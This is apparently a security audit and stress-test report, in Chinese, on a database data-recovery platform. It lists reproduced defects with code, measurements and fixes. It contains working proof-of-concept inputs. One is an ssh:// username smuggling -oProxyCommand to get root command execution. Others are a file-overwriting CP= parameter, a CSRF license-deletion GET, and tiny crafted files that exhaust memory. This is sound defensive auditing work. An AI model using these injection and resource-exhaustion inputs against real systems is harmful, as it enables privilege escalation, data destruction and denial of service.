# AIDBM 数据恢复平台 — 代码审计与压力/BUG 测试报告

**被测目标**：`192.168.220.133` (`ora133`) · `/opt/ORE-master` (git `201b714`, v2.1.0)
**部署产物**：`/usr/local/bin/aidbm` (PyInstaller 单文件, 69 MB, 内嵌 Python 3.14.3)
**授权**：`/root/.phoenix/license.key` (AIDBM-133, 有效期至 2027-10-12, 特性 oracle/mysql/pg/fs/web)
**测试时间**：2026-10-20
**测试方式**：① 源码静态审计（4 个并行审计代理，覆盖 web/core/repair/recovery/cli/mysqlrec/pgrec/dmrec/linux_recovery）② 在目标机部署产物上做黑盒压力与攻击复现 ③ 在 Python 3.14.3 上对源码做白盒复现与内存测量 ④ 单元测试套件回归

---

## 一、结论摘要

代码整体工程质量良好（分层清晰、异常体系完整、审计日志、备份机制、checkpoint/resume 设计齐全），但**安全边界与资源边界存在系统性缺陷**。工具的核心定位是"解析被损坏/不可信的磁盘文件"，因此所有长度、数量、偏移字段都来自攻击者可控的文件内容——代码中大量存在"直接信任文件字段 → 直接用于分配内存 / 循环次数 / 文件偏移"的模式。

**实测共确认 24 个可在目标机上复现的缺陷**，其中 3 个 Critical、8 个 High。

| 等级 | 数量 | 代表性问题 |
|---|---|---|
| Critical | 3 | bbed `undo` 写坏**错误**的块；`ssh://` 用户名字段注入 → 本地 root 命令执行；64 KB 镜像 → 8 GB 内存耗尽 |
| High | 8 | 上传接口绕过授权门；`CP=` 参数可覆写任意文件；授权状态被 CSRF 删除；512 MB 上传放大 2.05× 内存；binlog 131 字节 → 4.3 GB 分配；`asm scan` 无限扫描；`recoverdev` 生成 7.5 TB 文件；PG 内容雕刻功能 100% 崩溃 |
| Medium | 13 | 作业取消无效、连接复位、审计缺口、密码泄漏、CLI 栈回溯等 |
| Low | 若干 | 端口探测 TOCTOU、会话表无上限、审计日志无轮转等 |

**最需要优先处理的三件事**：
1. `cli/bbed.py` 的 undo 栈未记录块号 —— 这是**数据取证工具本身破坏证据**的缺陷，且无声无息。
2. `recovery/remote.py` + `cli/handlers.py` 的 ssh 目标拼装未校验用户名 —— `aidbm recover-any` 变成 root 提权执行器。
3. 所有二进制解析器的"文件字段 → 分配大小"路径缺少上限校验 —— 一个 64 KB 的文件可以吃掉整机内存。

---

## 二、已在目标机 (192.168.220.133) 实测复现的缺陷

### C-1 【Critical】`bbed undo` 把旧镜像写进了**当前块**，破坏无关的数据块

**位置**：`oracle_block_fix/cli/bbed.py:552,604,636,652,664`（压栈）与 `bbed.py:692-698`（出栈）

```python
552:  self.undo_stack.append((self.cur_file, original))   # 只存 (文件序号, 旧字节)
...
695:  fno, before = self.undo_stack.pop()
696:  self.files[fno].write_block(self.block, before, backup=False)   # 用了“当前块”
```

撤销栈没有记录**块号**，因此 `undo` 把被编辑块的旧内容写进**当时正在选中的块**，并且 `backup=False` 连兜底备份都关掉。

**实测（目标机）**：

```
BBED> undo: block 2 of file 0 restored (before-image)
BBED> kcbh.type = 6
  block0 -> ORIGINAL bytes of block0   type_byte=0x06
  block1 -> MODIFIED data (undo target) type_byte=0x05   <-- 编辑没被撤销
  block2 -> ORIGINAL bytes of block1   type_byte=0x06   <-- block2 被 block1 的旧字节覆盖
  RESULT: *** CORRUPTION CONFIRMED ***
```

**影响**：DBA 在做例行修改后随手 `undo`，会静默摧毁另一个数据块，**无备份、无提示**。对取证工具而言这是最不可接受的缺陷类型。

**修复**：`undo_stack` 元素改为 `(file_index, block_no, before_bytes)`；`undo` 时用记录的块号而不是 `self.block`；写回时强制 `backup=True`。

---

### C-2 【Critical】`recover-any` 的 `ssh://` 用户名字段可注入 ssh 选项 → 本地 root 命令执行

**位置**：`cli/handlers.py:1813-1822` → `recovery/remote.py:34` → `recovery/orchestrator.py:290-296`

```python
1816:  user, _, host = creds.partition("@")     # user 完全不校验
...
remote.py:34:  args.append("%s@%s" % (t.user or "root", t.host))
```

用户名以 `-` 开头时会被 ssh 当成选项。实测抓取到的 argv：

```
argv[1]=<-p>  argv[2]=<22>  argv[3]=<-o>  argv[4]=<ConnectTimeout=8>
argv[5]=<-o>  argv[6]=<StrictHostKeyChecking=no>
argv[7]=<-oProxyCommand=id>/tmp/PWNED@127.0.0.1>      <-- 注入的选项
argv[8]=<uname -a>
```

**实测（目标机，以 root 身份）**：

```
$ aidbm recover-any 'ssh://-oProxyCommand=id>/tmp/PWNED@127.0.0.1:22:/tmp/x' --probe-only
$ ls -la /tmp/PWNED@127.0.0.1
-rw-r--r-- 1 root root 39 ... /tmp/PWNED@127.0.0.1
$ cat /tmp/PWNED@127.0.0.1
uid=0(root) gid=0(root) groups=0(root)
```

ssh 通过 `/bin/sh -c` 执行了注入的 `ProxyCommand`，**以 root 身份取得代码执行**。

**修复**：`user` 必须匹配 `^[A-Za-z0-9._-]+$` 且不得以 `-` 开头；`host` 同理；更稳妥的做法是改用 `--` 分隔符或以 `user@host` 形式传入并对整体做白名单校验。

---

### C-3 【Critical】64 KB 的 ext4 镜像 → 峰值 RSS 线性放大到声明文件名的 ~2 倍

**位置**：`linux_recovery/ext4_undelete.py:235-239`（`read_file_data`）

```python
235:  if inode.size > max_size:      # max_size = 4 GiB
236:      raise ValueError(...)
239:  data = bytearray(inode.size)   # inode.size 完全来自文件头
```

`inode.size` 是 ext4 inode 表里的 `i_size_lo/i_size_high`，攻击者完全可控。`bytearray(n)` 会**清零**，因此所有页都会被真实写入 → 这是**实打实的 RSS**，不是虚拟内存。

**实测（目标机，64 KB 镜像）**：

| 镜像大小 | inode 声明大小 | 峰值 RSS (VmHWM) | 峰值虚拟 (VmPeak) | 结果 |
|---|---|---|---|---|
| 64 KiB | 0.25 GiB | **535 MB** | 666 MB | 写出 rec_11.bin |
| 64 KiB | 1.00 GiB | **2,071 MB** | 2,202 MB | 写出 rec_11.bin |
| 64 KiB | 4.00 GiB (上限) | 预计 **≈ 8 GiB** | — | 本机 3.7 GB → 必被 OOM kill |

目标机只有 3.7 GB 内存且同时跑着 Oracle/MySQL/PostgreSQL/MongoDB/ES，因此按 1 GiB 封顶实测以免拖垮生产库。放大倍数 ≈ 2× 声明大小（`bytearray` + `bytes(data)` 二次拷贝）。

同时它还会**把声明大小的文件写到磁盘**（1 GiB 镜像写出 1 GiB 文件）→ 内存 + 磁盘双重耗尽。

另注：`scan()` 用 `except Exception` 吞掉了 `MemoryError`，扫描结果显示 `recovered 1/1` 却**一个文件都没产出**，无任何错误提示。

**修复**：`max_size` 必须可配置且默认远小于 4 GiB（如 64 MB）；对 `inode.size` 与实际块映射长度做交叉校验（声明大小 > 块数 × 块大小 即拒绝）；`read_file_data` 改为**流式写盘**而不是先全量进内存。

---

### H-1 【High】`/api/upload` 绕过授权门

**位置**：`web/server.py:226-264`（`_do_upload`），`web/server.py:167-169`（分派）

```python
167:  if parsed.path == "/api/upload":
168:      self._do_upload()          # 先分派
169:      return
...
201:  if parsed.path not in _LIC_POST and not _licensed():   # 授权检查在后面
202:      self._send_json(_api_403())
```

`_do_upload` 内只有 `AUTH.check()`，**没有 `_licensed()`**。函数 docstring 写的是 "auth + license enforced"，与实现不符。

**实测（目标机，先把授权置为失效）**：

```
/api/dict   -> code=403  产品未授权，请前往授权页面
/api/upload -> ok=True   {'path': '/root/aidbm/uploads/nolic.bin', 'name': 'nolic.bin', 'size': 512}
```

**影响**：未授权部署可以任意上传文件（配合 C-3 即为远程 OOM 攻击链），商业授权形同虚设。

---

### H-2 【High】`CP=` 参数 → 任意文件覆写

**位置**：`web/api.py:1135`（`CP` 原样透传）→ `web/jobs.py:80`（`checkpoint_path`）→ `web/jobs.py:145-151`（`clear_checkpoint`）/ `web/jobs.py:113-130`（`save_checkpoint`）

`CP` 从未校验。任务失败/取消时 `save_checkpoint()` 会把 JSON 写到该路径；任务成功时 `clear_checkpoint()` 会 `os.remove()` 该路径。

**实测（目标机）**：

```
$ echo 'ORIGINAL-SENTINEL-CONTENT' > /tmp/aidbm_victim2.txt
$ POST /api/job/submit  task=linux.carve&CP=/tmp/aidbm_victim2.txt&file=/nonexistent
$ cat /tmp/aidbm_victim2.txt
{"task": "linux.carve", "key": "3c358936a2343231", "cursor": 0, "extra": {"reason": "error"}, ...}
```

哨兵内容被 checkpoint JSON 完全替换。

**影响**：可删除 `~/.tianshu/audit.jsonl`（**摧毁取证工具的审计链**）、`~/.phoenix/license.key`、任意证据文件；也可覆写任意可写文件。

**修复**：`CP` 必须限制在恢复根目录内（`os.path.realpath` 前缀校验），或直接移除用户自定义 `CP` 的能力。

---

### H-3 【High】`GET /api/license/deactivate` 删除生产授权文件（CSRF）

**位置**：`web/server.py:154-162`（GET 分支）+ `web/api.py` 的 `handle_license_deactivate`

`do_GET` 对 `/api/` 前缀统一调用 `api.handle(path, {})`，而 deactivate 处理器忽略表单直接执行删除。Cookie 是 `SameSite=Lax` —— 顶级跨站 **GET 导航会带上 Cookie**，因此一个链接即可触发。

**实测（目标机）**：

```
GET /api/license/deactivate  ->  {"ok": true, "data": {"deactivated": true}}
$ ls /root/.phoenix/
license.key.bak          <-- license.key 已被删除
```

（测试后已用备份恢复。）

**修复**：`deactivate` 必须只允许 POST；全局加 `Origin`/`Referer` 校验或 CSRF token。

---

### H-4 【High】上传接口内存放大 2.05×，512 MB 上传 → 1.08 GB RSS

**位置**：`web/server.py:227-249`

```python
227:  """... body is spooled to a temp file (never fully in memory)."""   # 与实现不符
...
249:      body = tmp.read()                 # 整个 body 读回内存
```

`web/api.py:185` 又做一次切片拷贝 `payload = body[head_end+4:nxt-2]`，`api.py:193` 再写盘。

**实测（目标机，VmHWM 采样）**：

| 上传大小 | 服务端 RSS 基线 | 上传中峰值 RSS | 放大 |
|---|---|---|---|
| 512 MB | 30.4 MB | **1,080 MB** | **2.05×** |

按文档的 4 GiB 上限外推：峰值 RSS ≈ **8.2 GB** —— 该机只有 3.7 GB 内存，必被 OOM kill。

**修复**：multipart 解析必须**流式**落盘（`http.client`/`email` 边读边写），`handle_upload` 改为接收文件路径而非 bytes。

---

### H-5 【High】未认证 POST 在鉴权前就把整个请求体读进内存，且无大小上限

**位置**：`web/server.py:170-171` → `web/server.py:198`

```python
170:  length = int(self.headers.get("Content-Length", 0) or 0)
171:  body = self.rfile.read(length) if length else b""     # 先读，后鉴权
...
198:  if not AUTH.check(self._cookie_token()):              # 鉴权在读之后
```

无上限、无预分配检查。`Content-Length: 500000000` 即要求服务端吃下 500 MB。

同段还有两个衍生缺陷（实测确认）：
- **负数 Content-Length**：`read(-1)` 读到 EOF → **工作线程永久阻塞**（实测：3 秒后服务端仍无响应）。
- **非数字 Content-Length**：`int()` 抛 `ValueError`，未被捕获 → **连接被重置、客户端收不到任何 HTTP 响应**（实测 `Content-Length: abc` 返回空）。`BaseHTTPRequestHandler` 只捕获 `TimeoutError`，异常直达 `socketserver.handle_error` → stderr 打印完整栈。

**修复**：读取前校验 `0 < length <= MAX_BODY`，用 `rfile.readinto` 分块读并在读满后关闭连接；把 `do_POST`/`do_GET` 整体包 try/except 并返回 400/500 JSON。

---

### H-6 【High】MySQL binlog：131 字节文件触发 4.3 GB 分配

**位置**：`mysqlrec/binlog.py:590`（事件体）、`binlog.py:544`（FDE）

```python
590:  body = self.fh.read(size - self.header_len)   # size 是文件里的 u32，无上限
```

**实测**：
- Python 3.14.3（本地，tracemalloc）：`BinlogReader.events()` 峰值分配 **4,295 MB**，输入文件 **131 字节**。
- 目标机系统 Python 3.6.8：`read(4 GiB)` 使 **VmPeak = 4,321,588 kB（4.12 GiB 虚拟映射）**，VmHWM 仅 5.8 MB（未触碰页不计 RSS）。
- 目标机部署产物（内嵌 Python 3.14.3）：VmPeak 151 MB / VmHWM 19 MB —— 3.14 改变了 `BufferedReader.read(n)` 的预分配行为。

> 即：**版本相关**，但代码本身无条件信任长度字段，缺乏上限校验；在 3.6 或设置了 `vm.overcommit_memory=2` / `ulimit -v` 的环境下即为 4 GB 分配。

**修复**：`size` 必须与 `self.file_size - pos` 交叉校验；读取长度上限化。

---

### H-7 【High】`asm scan` 的扫描次数来自文件头 → 4 KB 文件导致近无限扫描

**位置**：`recovery/asm.py:118-124`（`num_aus`）、`asm.py:197-199`（循环）

```python
120:  if self.valid and int(self.fields.get("dsksize", 0)) > 0:
121:      return int(self.fields["dsksize"])        # 文件头里的 u32，未校验
...
197:  for au in range(num_au):
198:      f.seek(au * ausize); head = f.read(probe_len)
```

**实测（目标机）**：构造 4096 字节的合法 ASM 头（`dsksize=0xFFFFFFFF`, `ausize=1 MiB`）：

```
$ timeout 30 aidbm asm scan /tmp/asm_evil.img
exit=124   (30 秒超时仍在运行)
```

理论工作量：4.29e9 次迭代 × 每次最多 64 KiB 读 ≈ **281 TB** I/O。

**修复**：`num_aus` 必须取 `min(dsksize, file_size // ausize)`；`MAXAU` 不能默认为 0（= 不限）。

---

### H-8 【High】`recoverdev` 按未校验的 JSON 字段确定输出大小 → 7.5 TB 文件 + 挂死

**位置**：`recovery/recoverdev.py:71-77, 99`

```python
71:  max_bno = max(int(fr.get("end_bno", 0)) for fr in frags)   # 直接来自 scan.json
73:  out_size = size_blocks * blksize
77:  f.truncate(out_size)
```

**实测（目标机）**：

```
$ aidbm recoverdev scan.json OUTPUT=big.dbf     # end_bno=1000000000, blksize=8192
-rw-r--r-- 1 root root 8192000008192  big.dbf      <-- 7.5 TB 逻辑大小
exit=137   (SIGKILL)
```

**内核 OOM killer 记录（`dmesg`，直接证据）**：

```
Out of memory: Kill process 22591 (aidbm) score 576 or sacrifice child
Killed process 22591 (aidbm), UID 0, total-vm:5315904kB, anon-rss:2998764kB
```

即：**一个 231 字节的 JSON 文件**就能让 root 进程被内核 OOM killer 杀掉
（`for bno in range(1e9)` 逐块构建 `blockmap` 字典，匿名 RSS 涨到 3.0 GB）。
在另一次采样中同一命令表现为 `exit=124`（45 s 超时仍在跑）——两种表现取决于当时可用内存。

Linux 上输出是稀疏文件（未立即占盘），但**输出路径被占用**、随后循环持续吃内存；
在不支持稀疏文件的平台（如 Windows）还会真实写入 TB 级数据。

**修复**：`end_bno` 必须与源文件实际大小交叉校验；输出大小设上限；用 `.partial` 后缀 + 完成后原子改名。

---

### H-9 【High】PostgreSQL 内容雕刻功能 100% 崩溃（`unpack` 项数不匹配）

**位置**：`pgrec/carve.py:20-22`

```python
20:  (_lsn, _cks, _flags, lower, upper, special,
21:   pv, _prune) = __import__("struct").unpack_from("<I I H H H H H H I", blk, 0)
```

格式串给出 **9** 个值，左边只有 **8** 个名字。

**实测（本地，源码直跑）**：

```
$ carve("pg.dat", [], "out_pg")
RAISED ValueError: too many values to unpack (expected 8, got 9)
```

**任何 ≥8 KB 的输入都会崩溃 —— 该功能完全不可用**（且 `carve()` 内部没有捕获）。

同一文件还有第二个致命错误：`pgrec/carve.py:27` 的判定写作 `PAGE_HEADER_SZ <= upper <= lower`，而 PostgreSQL 实际是 `pd_lower <= pd_upper`（同项目 `pgrec/pages.py:94` 是对的）。即使修好第 4 行，这个谓词对**合法页面永远为假**，雕刻结果恒为空。

**修复**：修正解包项数与比较方向，并补一条"用真实 PG heap 页做单测"的回归用例。

---

### M-x 【Medium】汇总

| 编号 | 问题 | 位置 | 实测 |
|---|---|---|---|
| M-1 | **作业取消是空操作**：`/api/job/cancel` 返回 `cancelled:true`，但任务无人观察停止标志（`Job.tick()` 从未被任何任务工厂调用），状态最终被 worker 覆写成 `done` | `web/jobs.py:154,227`；`web/api.py` 任务工厂 | 目标机：状态时间线 `['done'×8]`，取消后仍跑完 |
| M-2 | **GET 接口忽略查询串**：`do_GET` 一律传空表单 | `web/server.py:161` | 目标机：`GET /api/job/status?id=x` → `unknown job id` |
| M-3 | **并发连接被复位**：40 路并发作业提交，12 路 `ConnectionResetError` | `http.server` 默认 backlog | 目标机实测 12/40 失败，服务存活 |
| M-4 | **登录无限速**：无锁定、无延迟 | `web/auth.py:49-56` | 目标机：300 次登录全部成功，71 次/秒 |
| M-5 | **会话表无上限**，过期 token 只在再次提交时才清除 | `web/auth.py:47,58-66` | 代码审计 |
| M-6 | **授权状态进程内缓存**：删掉 license 文件不会吊销授权；放回文件也不会重新激活，必须重启进程 | `licensing/guard.py:20-57` | 目标机：删文件后 `/api/license` 仍 `licensed:true`；放回后仍 `licensed:false`，重启才恢复 |
| M-7 | **审计凭证脱敏失效**：`_SENSITIVE` 含 `"PASS"/"PWD"`，但比较前已 `lower()`，这两个键永远匹配不上 | `core/audit.py:21,33` | 代码审计（`pwd`/`pass` 明文落盘） |
| M-8 | **`--probe-only` 不写审计**：函数在 `audit.record()` 之前 `return 0` | `cli/handlers.py:1944-1945` vs `1973` | 目标机：审计行数 = 0 |
| M-9 | **DB 密码泄漏到 stdout 与审计链**：`print("target : %s" % args.target)`，且 `detail["target"]` 未脱敏 | `cli/handlers.py:1924,1963,1974` | 目标机：stdout 打印 `oracle://sys:SuperSecret123@...`；audit.jsonl 中命中 1 次 |
| M-10 | **CLI 参数错误 → 裸栈回溯，退出码 1 而非约定的 2** | `cli/handlers.py:726,966,1507,1554,2337` | 目标机 5/5 复现：`ValueError`/`IndexError` 栈回溯，exit=1 |
| M-11 | **在线实例接口路径穿越**：`db=../../../../etc` → `dbdir=/var/lib/mysql/../../../../etc` | `web/api.py:986,999` | 目标机实测 |
| M-12 | **`repair` 修复 SCN 后不更新 tailchk**；`modify` 改 `seq`/`bas` 同样留下旧 tailchk | `repair/engine.py:196-202`；`repair/modify.py:66-71` | 代码审计 + 子代理实测（tailchk 校验仍失败） |
| M-13 | **`expected_rdba` 整数溢出**：`rfile` 取自 u16 未校验，`struct.pack(">I")` 抛 `struct.error`（非 `ObfError`）；>4M 块时 rdba 溢出到别的文件 | `core/oracle.py:136-149` | 子代理实测 |
| M-14 | **`write_block` 不校验块号**，可把数据文件静默撑大；且**备份的是新数据而非原数据** | `core/blockio.py:229-246` | 子代理实测：16 KB 文件被写成 4,100,096 字节 |
| M-15 | **数据文件一律以 `rb+` 打开**，只读挂载的证据文件根本无法分析 | `core/blockio.py:50-56` | 子代理实测 |
| M-16 | **审计日志无上限、无轮转**；崩溃截断的一行会把下一条记录粘成一条不可解析的行，两条都丢失 | `core/audit.py:60-89` | 子代理实测 |
| M-17 | **`new_run_dir` 秒级时间戳 + `exist_ok=True`** → 同一秒的两次恢复共用输出目录，后一次覆盖前一次 | `core/recovery_store.py:28-38` | 子代理实测 |
| M-18 | **`new_run_dir(suffix)` 未净化** → 可逃出恢复根目录 | `core/recovery_store.py:25-39` | 子代理实测 |
| M-19 | **`kb update` 路径穿越 + 无 TLS + 无大小上限**；远端 `source` 字段可把 JSON 写到 `~/.ore/kb` 之外 | `recovery/knowledge_base.py:114-137` | 子代理实测：写到 `C:\Users\<user>\x.json` |
| M-20 | **`remote_freeze` 兜底把 `/dev/sda` 设为只读**（设备探测失败时） | `recovery/remote.py:38-65` | 代码审计 |
| M-21 | **`pull_image` 失败/超时后仍返回成功路径**，留下 0 字节或半截镜像 | `recovery/remote.py:94-117` | 代码审计 |
| M-22 | **`linux-recover ro` 会把 `/` 直接 remount 成只读**；且 `blockdev --setro` 对已挂载 rw 文件系统**并不阻止写入**（会给出虚假保证） | `linux_recovery/safety.py:29-40`；`cli/handlers.py:2056` | 代码审计 |
| M-23 | **`_quote_ident` 未转义内嵌双引号** → 生成的 flashback 脚本可注入 SQL | `recovery/ora_online.py:27-35` | 代码审计 |
| M-24 | **密码进 argv**：`sqlplus -L user/pwd@dsn`、`mysql -p<pwd>` → 本地 `ps` 可见 | `recovery/ora_online.py:43`；`orchestrator.py:156,210,497`；`web/api.py:962` | 代码审计 |

---

## 三、压力测试数据

### 3.1 单元测试回归（本地 Python 3.14.3，源码直跑）

```
Ran 352 tests in 12.6s
FAILED (failures=7, errors=7, skipped=18)
```

- 7 个失败 **全部是授权门拦截**（`code: 403 产品未授权`）—— 说明 **CI（`.github/workflows/ci.yml`）在没有 license 的 runner 上必然红灯**，仓库宣称的"362/362 全绿"不可复现。
- 7 个 error：`test_linux_carve` / `test_linux_cli` 需要真实 ext4 设备，`test_mysql_recovery` 的 FRM 解析用例失败，`test_gzip_bomb_is_bounded` 失败。
- 18 个 skipped。

### 3.2 Web 控制台压力（目标机）

| 场景 | 结果 |
|---|---|
| 200 条并发空闲连接 | 服务存活，RSS 无异常增长 |
| 40 路并发作业提交 | **12 路 `ConnectionResetError`**，服务仍存活 |
| 300 次连续登录 | **全部成功，71 次/秒**，无锁定/无验证码 |
| 512 MB 上传 | **RSS 30 MB → 1,080 MB（2.05×）**，耗时 20.7 s |
| 40 秒上传 4 GiB（未执行，内存不足） | 外推峰值 ≈ 8.2 GB → 必 OOM |
| 负数 Content-Length | 工作线程永久阻塞，服务不响应该连接 |
| 非数字 Content-Length | 连接被重置，**无任何 HTTP 响应** |
| 作业取消 | API 返回成功，任务实际跑完，状态 `done` |

### 3.3 CLI / 引擎压力（目标机）

| 场景 | 结果 |
|---|---|
| `bbed` 编辑 + `undo` | **写坏错误的块**（见 C-1） |
| `asm scan` 4 KB 构造文件 | 30 s 仍未结束（exit 124），理论 281 TB I/O |
| `recoverdev` `end_bno=1e9` | 生成 **7.5 TB** 文件 + 挂死（exit 124） |
| `linux-recover scan` 64 KB ext4 镜像 | 峰值 RSS **535 MB**（0.25 GiB 声明）/ **2,071 MB**（1 GiB 声明） |
| `mybinlog` 131 字节构造文件 | 4,295 MB Python 级分配（3.14）；3.6 上 4.12 GiB 虚拟映射 |
| 参数错误 5 组 | **5/5** 裸栈回溯，exit=1（约定应为 2） |
| `recover-any oracle://user:pass@...` | 密码进入 stdout 与 audit.jsonl |
| `recover-any --probe-only` | **不产生任何审计记录** |

### 3.4 目标机资源前后对比

```
测试前: Mem available 2,438 MB   / 磁盘 91% used
测试后: Mem available 2,732 MB   / 磁盘 91% used
```

测试期间**未**对生产数据库（Oracle 1521 / MySQL 3306 / PostgreSQL 5432 / Mongo 27018 / ES 9200）造成影响；授权文件、审计日志、临时文件均已还原并核验。

---

## 四、静态审计发现的问题清单（未逐条实机复现，由 4 个审计代理逐行验证）

<details>
<summary><b>core / repair（core/constants, blockio, header, oracle, rowdata, audit, recovery_store；repair/engine, modify）</b></summary>

| 级别 | 问题 | 位置 |
|---|---|---|
| HIGH | `analyze_file()` 把**每个块**的结果全量驻留内存：实测 536 B/块 → 100 GB 文件 ≈ 6.5 GB 列表 + 2.5 GB JSON + 响应序列化再拷一份 ≈ **11.5 GB** | `repair/engine.py:97-108` |
| HIGH | `fix_blkscn` 改了 SCN base 却**不重算 tailchk**，修完仍 `tailchk ERR` | `repair/engine.py:196-202` |
| HIGH | `modify` 改 `seq`/`bas_kcbh` 留下过期 tailchk（尾校验是这两项的输入） | `repair/modify.py:66-71` |
| HIGH | `modify` 把**只对块 1 有效**的 kcvfh 字段（dbname/tsname/dbi/fsz）写到任意数据块 | `repair/modify.py:51-74` |
| HIGH | `expected_rdba` 溢出 → `struct.error` 裸崩；rdba 块号 22 位未掩码 | `core/oracle.py:136-149` |
| MED-HIGH | `write_block` 不校验块号 → 数据文件被静默撑大；负块号 → 未捕获 `OSError` | `core/blockio.py:229-246` |
| MED-HIGH | 数据文件一律 `rb+` 打开 → 只读证据文件无法分析 | `core/blockio.py:50-56` |
| MEDIUM | `write_block(backup=True)` 备份的是**新数据**不是原数据 | `core/blockio.py:237-238` |
| MEDIUM | 审计日志无上限/无轮转；`tail()` 全量重解析 | `core/audit.py:67-89` |
| MEDIUM | 崩溃截断的 JSONL 行会把下一条粘成一条，两条审计记录同时丢失 | `core/audit.py:60-81` |
| MEDIUM | 凭证脱敏因 `lower()` 失效，`pwd`/`pass` 明文落盘 | `core/audit.py:21,33` |
| MEDIUM | `new_run_dir(suffix)` 未净化 → 路径穿越 | `core/recovery_store.py:25-39` |
| MEDIUM | `new_run_dir` 秒级时间戳 + `exist_ok` → 同秒两次恢复共用目录 | `core/recovery_store.py:28-38` |
| MEDIUM | `DatafileHeader.parse()` 短块抛未捕获 `struct.error` | `core/header.py:56-72` |
| MEDIUM | `TableDataBlock` 接受 20 字节"块"后 `IndexError` | `core/rowdata.py:325-350` |
| MEDIUM | `_probe()` 在无法读取块 2 时**不校验字节序**，直接返回小端 | `core/blockio.py:119-133` |
| MEDIUM | `initfake`/`rebuildhdr` 不校验文件类型/块大小 → 可覆写任意文件的首块 | `repair/modify.py:148-344` |
| LOW-MED | `write_block` 忽略 `fh.write()` 返回值；`unbuffered=True` 用裸 `FileIO`，短写不重试 | `core/blockio.py:52,241` |
| LOW | `audit.record()` 吞掉所有异常，无参数字段上限 | `core/audit.py:46-64` |
| LOW | 块校验和是 O(block_size/2) 次 `unpack_from`：实测 0.625 ms/8K 块 → 100 GB 需 2.3 h | `core/oracle.py:86-92` |
| LOW | `block_size_from_frmt()` 接受非法格式字节 | `core/constants.py:275-282` |
| LOW | `ModifyEngine.FIELDS` 是过期的 legacy 表 | `repair/modify.py:16` |

</details>

<details>
<summary><b>recovery / cli（orchestrator, asm, dictrec, expparse, extent, knowledge_base, ora_online, recoverdev, remote, scandev, unloader；cli/commands, handlers, bbed）</b></summary>

| 级别 | 问题 | 位置 |
|---|---|---|
| CRITICAL | `bbed undo` 写坏错误的块 | `cli/bbed.py:692-698` |
| HIGH | DB 密码进 stdout 与审计链 | `cli/handlers.py:1924,1963,1974` |
| HIGH | ssh 参数注入 → 本地 RCE | `cli/handlers.py:1813-1822`；`recovery/remote.py:34` |
| HIGH | `remote_freeze` 兜底 `blockdev --setro /dev/sda` | `recovery/remote.py:38-65` |
| HIGH | `pull_image` 失败/超时仍返回成功路径 | `recovery/remote.py:94-117` |
| HIGH | `kb update` 路径穿越 + 无 TLS + 无上限读取 | `recovery/knowledge_base.py:114-137` |
| HIGH | `asm scan` 用文件头的 `dsksize` 当 AU 数 | `recovery/asm.py:118-124,197` |
| HIGH | 整文件 `f.read()` 无上限（`dumpexp` / `myfix` / `dmscan` / `linux-recover scan` 哈希） | `recovery/expparse.py:169`；`cli/handlers.py:1570,2593,1730` |
| HIGH | `unload` 把**全部行**物化在内存再落盘 | `recovery/unloader.py:74-130` |
| HIGH | `recoverdev` 按 JSON 字段定输出大小 → TB 级 | `recovery/recoverdev.py:71-77` |
| MEDIUM | `extent` 展开循环由文件长度决定 → CPU 挂死 | `recovery/extent.py:195-201` |
| MEDIUM | `scandev`→`recoverdev` 内存爆炸（1 TB 盘 ≈ 3-4 GB + 900 MB JSON） | `recovery/scandev.py:101-127`；`recoverdev.py:46-88` |
| MEDIUM | 密码进 sqlplus argv；`_quote_ident` 可注入 SQL | `recovery/ora_online.py:27-46` |
| MEDIUM | Oracle 在线路径最长 48 分钟静默运行 | `recovery/ora_online.py:140-160` |
| MEDIUM | 5 处参数错误 → 栈回溯而非 exit 2 | `cli/handlers.py:726,966,1507,1554,2337`；`cli/bbed.py:526,614` |
| MEDIUM | `ora_online` 泄漏文件句柄 | `recovery/ora_online.py:118,137,163` |
| MEDIUM | `orchestrator` 泄漏 `Ext4Undelete` 句柄 | `recovery/orchestrator.py:579-585` |
| MEDIUM | `unload user` 触发 N+2 次全文件扫描 | `cli/handlers.py:901,907,911` |
| LOW-MED | 远程 DB 被**本地**探测（与注释相悖） | `recovery/orchestrator.py:301-307` |
| LOW | `file_type` 字段被塞进函数对象 → `TypeError` 隐患 | `recovery/orchestrator.py:316` |
| LOW | `asm disk` 泄漏文件句柄 | `cli/handlers.py:1071-1075` |
| LOW | MySQL binlog 闪回分支是**死代码**（reader 从未 open） | `recovery/orchestrator.py:485-491` |
| LOW | `aidbm --force` 意外启动 0.0.0.0:8080 的 Web 控制台 | `cli/commands.py:524-526` |
| LOW | `scandev` 拒绝含 `=` 的路径 | `cli/handlers.py:689-690` |
| LOW | `knowledge_base._pack_paths()` 的 `getmtime` 未保护 | `recovery/knowledge_base.py:91-96` |

</details>

<details>
<summary><b>mysqlrec / pgrec / dmrec / linux_recovery</b></summary>

| 级别 | 问题 | 位置 |
|---|---|---|
| CRITICAL | binlog 事件长度未设上限 → 4 GiB 分配（131 字节输入） | `mysqlrec/binlog.py:590,544` |
| CRITICAL | `ncol=0` 时 `_decode_image` 位置不前进 → 无限循环 + 行列表无限增长 | `mysqlrec/binlog.py:732-748` |
| CRITICAL | DM `_walk_rows_order` 死循环且**永远收集不到行** | `dmrec/pages.py:137-169` |
| CRITICAL | PG 雕刻 unpack 项数不匹配 → 任何输入必崩 | `pgrec/carve.py:20-22` |
| CRITICAL | PG 雕刻 `pd_lower/pd_upper` 比较反了 → 合法页恒被拒 | `pgrec/carve.py:27` |
| CRITICAL | ext4 `bytearray(inode.size)` → 8 KB 图像 4 GiB 分配 | `linux_recovery/ext4_undelete.py:239` |
| CRITICAL | ext4 展开表 `[phys.get(i) for i in range(max(phys)+1)]` → 最高 32 GiB 列表 | `linux_recovery/ext4_undelete.py:494` |
| CRITICAL | XFS `read_block(log_first, log_nblocks)` → 单次 16 TiB 读请求 | `linux_recovery/xfs_undelete.py:361` |
| HIGH | XFS `bytearray(size)` → 8 GiB/ inode | `linux_recovery/xfs_undelete.py:271,282` |
| HIGH | `1024 << s_log_block_size` → 4 字节字段造出 512 MiB 大整数 | `linux_recovery/ext4_undelete.py:104` |
| HIGH | `decompress_page()` **必然**抛 `struct.error`（24 字节缓冲写 offset 24）→ 压缩页被当明文解析 | `mysqlrec/pagereader.py:140-141` |
| HIGH | `find_root_from_inode` 无环检测 → 无限循环 | `mysqlrec/pagereader.py:186-216` |
| HIGH | 三处 zlib 解压**无 `max_length`**：实测 16 KB → 16 MB（1028×），SDI 路径峰值 152 MB | `mysqlrec/lob.py:161`；`pagereader.py:129`；`sdi.py:261` |
